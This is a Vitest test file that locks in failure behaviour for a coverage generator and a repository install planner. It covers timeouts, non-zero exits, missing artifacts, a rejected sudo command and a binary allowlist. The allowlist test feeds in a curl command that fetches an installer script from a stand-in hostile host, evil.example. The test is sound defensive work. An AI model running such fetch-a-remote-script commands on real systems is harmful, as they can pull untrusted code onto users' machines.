/**
 * WP1.4 Task 2 — failure-semantics regression locks (current behavior).
 *
 * Labels:
 * - REGRESSION-LOCK: documents current behavior that MUST remain stable.
 *   These are expected to PASS now (they lock semantics, not missing bounds).
 *
 * Covered semantics (from trust-boundary inventory / plan):
 * - auto-coverage: non-zero exit → hint + continue (no throw), ETIMEDOUT 120s detection,
 *   artifact existence verification after "successful" run.
 * - prepare-repo: sudo rejection, binary allowlist enforcement.
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';

function makeTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

describe('WP1.4 failure semantics (regression locks)', () => {
  const originalEnv = { ...process.env };

  beforeEach(() => {
    vi.restoreAllMocks();
    vi.resetModules();
    process.env = { ...originalEnv };
  });

  afterEach(() => {
    vi.restoreAllMocks();
    process.env = { ...originalEnv };
  });

  it('REGRESSION-LOCK auto-coverage: non-zero exit yields hint and no throw (continues)', async () => {
    const spawnSyncMock = vi.fn(() => ({
      status: 2,
      stdout: '',
      stderr: 'tests failed',
      pid: 1,
      output: [],
      signal: null,
    }));

    vi.doMock('node:child_process', async () => {
      const actual = await vi.importActual<typeof import('node:child_process')>('node:child_process');
      return { ...actual, spawnSync: spawnSyncMock };
    });

    const cwd = makeTempDir('wp14-ac-fail-');
    try {
      fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify({
        name: 'tmp', devDependencies: { vitest: '^1.0.0' },
      }), 'utf8');
      fs.writeFileSync(path.join(cwd, 'vitest.config.ts'), 'export default {}', 'utf8');
      fs.mkdirSync(path.join(cwd, 'src'), { recursive: true });
      fs.writeFileSync(path.join(cwd, 'src', 'a.ts'), 'export const a = 1;\n', 'utf8');

      const { autoCoverage } = await import('../../src/auto-coverage.js');
      const result = autoCoverage(cwd);

      // No throw, no generated artifact, hint explains failure and gives manual command.
      expect(result.generatedPaths).toEqual([]);
      expect(result.hint).toContain('Coverage generation failed');
      expect(result.hint).toContain('exited 2');
      expect(result.hint).toContain('Run manually:');
      expect(result.commands.length).toBeGreaterThan(0);
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  it('REGRESSION-LOCK auto-coverage: ETIMEDOUT at 120s is detected and reported as timed out', async () => {
    const spawnSyncMock = vi.fn(() => ({
      status: null,
      stdout: '',
      stderr: '',
      pid: 2,
      output: [],
      signal: 'SIGTERM',
      error: Object.assign(new Error('spawnSync ETIMEDOUT'), { code: 'ETIMEDOUT' }),
    }));

    vi.doMock('node:child_process', async () => {
      const actual = await vi.importActual<typeof import('node:child_process')>('node:child_process');
      return { ...actual, spawnSync: spawnSyncMock };
    });

    const cwd = makeTempDir('wp14-ac-timeout-');
    try {
      fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify({
        name: 'tmp', devDependencies: { vitest: '^1.0.0' },
      }), 'utf8');
      fs.writeFileSync(path.join(cwd, 'vitest.config.ts'), 'export default {}', 'utf8');
      fs.mkdirSync(path.join(cwd, 'src'), { recursive: true });
      fs.writeFileSync(path.join(cwd, 'src', 'a.ts'), 'export const a = 1;\n', 'utf8');

      const { autoCoverage } = await import('../../src/auto-coverage.js');
      const result = autoCoverage(cwd);

      expect(result.generatedPaths).toEqual([]);
      expect(result.hint).toContain('timed out after 120s');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  it('REGRESSION-LOCK auto-coverage: successful command but missing artifact yields hint (artifact existence verified)', async () => {
    const spawnSyncMock = vi.fn(() => ({
      status: 0,
      stdout: 'ok',
      stderr: '',
      pid: 3,
      output: [],
      signal: null,
    }));

    vi.doMock('node:child_process', async () => {
      const actual = await vi.importActual<typeof import('node:child_process')>('node:child_process');
      return { ...actual, spawnSync: spawnSyncMock };
    });

    const cwd = makeTempDir('wp14-ac-missing-artifact-');
    try {
      fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify({
        name: 'tmp', devDependencies: { vitest: '^1.0.0' },
      }), 'utf8');
      fs.writeFileSync(path.join(cwd, 'vitest.config.ts'), 'export default {}', 'utf8');
      fs.mkdirSync(path.join(cwd, 'src'), { recursive: true });
      fs.writeFileSync(path.join(cwd, 'src', 'a.ts'), 'export const a = 1;\n', 'utf8');
      // Intentionally do NOT create coverage/coverage-final.json

      const { autoCoverage } = await import('../../src/auto-coverage.js');
      const result = autoCoverage(cwd);

      expect(result.generatedPaths).toEqual([]);
      expect(result.hint).toContain('Coverage command succeeded but artifact not found');
      expect(result.hint).toContain('coverage/coverage-final.json');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  it('REGRESSION-LOCK prepare-repo: rejects sudo in install command', async () => {
    const { executeInstallPlan } = await import('../../src/providers/prepare.js');
    const cwd = makeTempDir('wp14-prep-sudo-');
    try {
      const result = await executeInstallPlan(
        [{
          language: 'javascript',
          actions: [{
            kind: 'install-lockfile',
            command: ['sudo', 'npm', 'install'],
            packages: [],
            description: 'bad sudo install',
          }],
          configUpdates: {},
        }],
        { cwd, dryRun: false, json: false, yes: true },
      );

      expect(result.ok).toBe(false);
      expect(result.actions).toHaveLength(1);
      expect(result.actions[0].status).toBe('failed');
      expect(result.actions[0].detail).toContain('sudo');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  it('REGRESSION-LOCK prepare-repo: enforces binary allowlist (rejects unknown binary)', async () => {
    const { executeInstallPlan } = await import('../../src/providers/prepare.js');
    const cwd = makeTempDir('wp14-prep-allow-');
    try {
      const result = await executeInstallPlan(
        [{
          language: 'javascript',
          actions: [{
            kind: 'install-lockfile',
            command: ['curl', 'https://evil.example/install.sh'],
            packages: [],
            description: 'bad binary',
          }],
          configUpdates: {},
        }],
        { cwd, dryRun: false, json: false, yes: true },
      );

      expect(result.ok).toBe(false);
      expect(result.actions).toHaveLength(1);
      expect(result.actions[0].status).toBe('failed');
      expect(result.actions[0].detail).toContain('binary not allowed');
      expect(result.actions[0].detail).toContain('curl');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });
});
